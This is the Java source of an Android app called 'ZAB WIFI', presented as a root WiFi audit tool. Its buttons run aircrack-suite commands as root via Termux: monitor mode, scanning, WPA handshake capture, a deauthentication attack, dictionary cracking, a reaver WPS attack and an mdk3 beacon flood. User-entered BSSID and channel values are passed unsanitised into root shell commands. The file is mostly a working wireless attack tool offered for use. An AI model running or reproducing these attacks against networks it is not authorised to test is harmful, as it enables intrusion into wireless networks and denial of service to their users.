package com.zab.wifi;

import android.app.Activity;
import android.os.Bundle;
import android.graphics.Color;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;

public class MainActivity extends Activity {

    private TextView outputView;
    private EditText etBssid;
    private EditText etChannel;

    // Termux binaries path - extend as needed
    private static final String TERMUX_PATH =
            "export PATH=/data/data/com.termux/files/usr/bin:$PATH; ";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        ScrollView scroll = new ScrollView(this);
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(30, 50, 30, 30);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);
        layout.setBackgroundColor(Color.rgb(10, 15, 28));

        TextView title = new TextView(this);
        title.setText("ZAB WIFI");
        title.setTextSize(32);
        title.setTextColor(Color.CYAN);
        title.setGravity(Gravity.CENTER);
        layout.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("ROOT WIFI AUDIT TOOL");
        subtitle.setTextColor(Color.WHITE);
        subtitle.setTextSize(14);
        subtitle.setGravity(Gravity.CENTER);
        subtitle.setPadding(0, 0, 0, 24);
        layout.addView(subtitle);

        // BSSID input
        etBssid = new EditText(this);
        etBssid.setHint("BSSID (AA:BB:CC:DD:EE:FF)");
        etBssid.setTextColor(Color.WHITE);
        etBssid.setHintTextColor(Color.GRAY);
        layout.addView(etBssid);

        // Channel input
        etChannel = new EditText(this);
        etChannel.setHint("Channel (1-13)");
        etChannel.setTextColor(Color.WHITE);
        etChannel.setHintTextColor(Color.GRAY);
        layout.addView(etChannel);

        addButton(layout, "1. ENABLE MONITOR MODE", () ->
                runRoot(TERMUX_PATH + "ifconfig wlan0 down; " +
                        "iwconfig wlan0 mode monitor; " +
                        "ifconfig wlan0 up"));

        addButton(layout, "2. SCAN NETWORKS (15s)", () ->
                runRoot(TERMUX_PATH + "timeout 15 airodump-ng wlan0"));

        addButton(layout, "3. CAPTURE HANDSHAKE", () -> {
            String bssid = getBssid();
            String ch = getChannel();
            if (bssid.isEmpty() || ch.isEmpty()) {
                appendOutput("BSSID and channel required.\n");
                return;
            }
            runRoot(TERMUX_PATH + "airodump-ng --bssid " + bssid +
                    " -c " + ch + " -w /sdcard/zab_capture wlan0");
        });

        addButton(layout, "4. DEAUTH ATTACK (10x)", () -> {
            String bssid = getBssid();
            if (bssid.isEmpty()) {
                appendOutput("BSSID required.\n");
                return;
            }
            runRoot(TERMUX_PATH + "aireplay-ng --deauth 10 -a " + bssid + " wlan0");
        });

        addButton(layout, "5. CRACK HANDSHAKE", () ->
                runRoot(TERMUX_PATH + "aircrack-ng -w /sdcard/wordlist.txt " +
                        "/sdcard/zab_capture-01.cap"));

        addButton(layout, "6. WPS ATTACK (REAVER)", () -> {
            String bssid = getBssid();
            if (bssid.isEmpty()) {
                appendOutput("BSSID required.\n");
                return;
            }
            runRoot(TERMUX_PATH + "reaver -i wlan0 -b " + bssid + " -vv");
        });

        addButton(layout, "7. BEACON FLOOD (MDK3)", () ->
                runRoot(TERMUX_PATH + "mdk3 wlan0 b -f /sdcard/ssids.txt"));

        addButton(layout, "8. DISABLE MONITOR MODE", () ->
                runRoot(TERMUX_PATH + "ifconfig wlan0 down; " +
                        "iwconfig wlan0 mode managed; " +
                        "ifconfig wlan0 up"));

        outputView = new TextView(this);
        outputView.setTextColor(Color.GREEN);
        outputView.setTextSize(12);
        outputView.setPadding(0, 24, 0, 0);
        outputView.setText("Ready.\n");
        layout.addView(outputView);

        scroll.addView(layout);
        setContentView(scroll);
    }

    private void addButton(LinearLayout parent, String text, Runnable action) {
        Button btn = new Button(this);
        btn.setText(text);
        btn.setAllCaps(false);
        btn.setOnClickListener(v -> action.run());
        parent.addView(btn);
    }

    private String getBssid() {
        return etBssid.getText().toString().trim();
    }

    private String getChannel() {
        return etChannel.getText().toString().trim();
    }

    private void appendOutput(String msg) {
        runOnUiThread(() -> {
            outputView.append(msg);
            outputView.append("\n");
        });
    }

    private void runRoot(String command) {
        new Thread(() -> {
            Process process = null;
            try {
                process = Runtime.getRuntime().exec("su");
                OutputStream os = process.getOutputStream();
                os.write((command + "\nexit\n").getBytes());
                os.flush();
                os.close();

                BufferedReader reader = new BufferedReader(
                        new InputStreamReader(process.getInputStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = reader.readLine()) != null) {
                    sb.append(line).append("\n");
                    final String l = line;
                    runOnUiThread(() -> outputView.append(l + "\n"));
                }
                reader.close();
                process.waitFor();
                appendOutput("--- DONE ---");
            } catch (Exception e) {
                appendOutput("ERROR: " + e.getMessage());
            } finally {
                if (process != null) process.destroy();
            }
        }).start();
    }
}
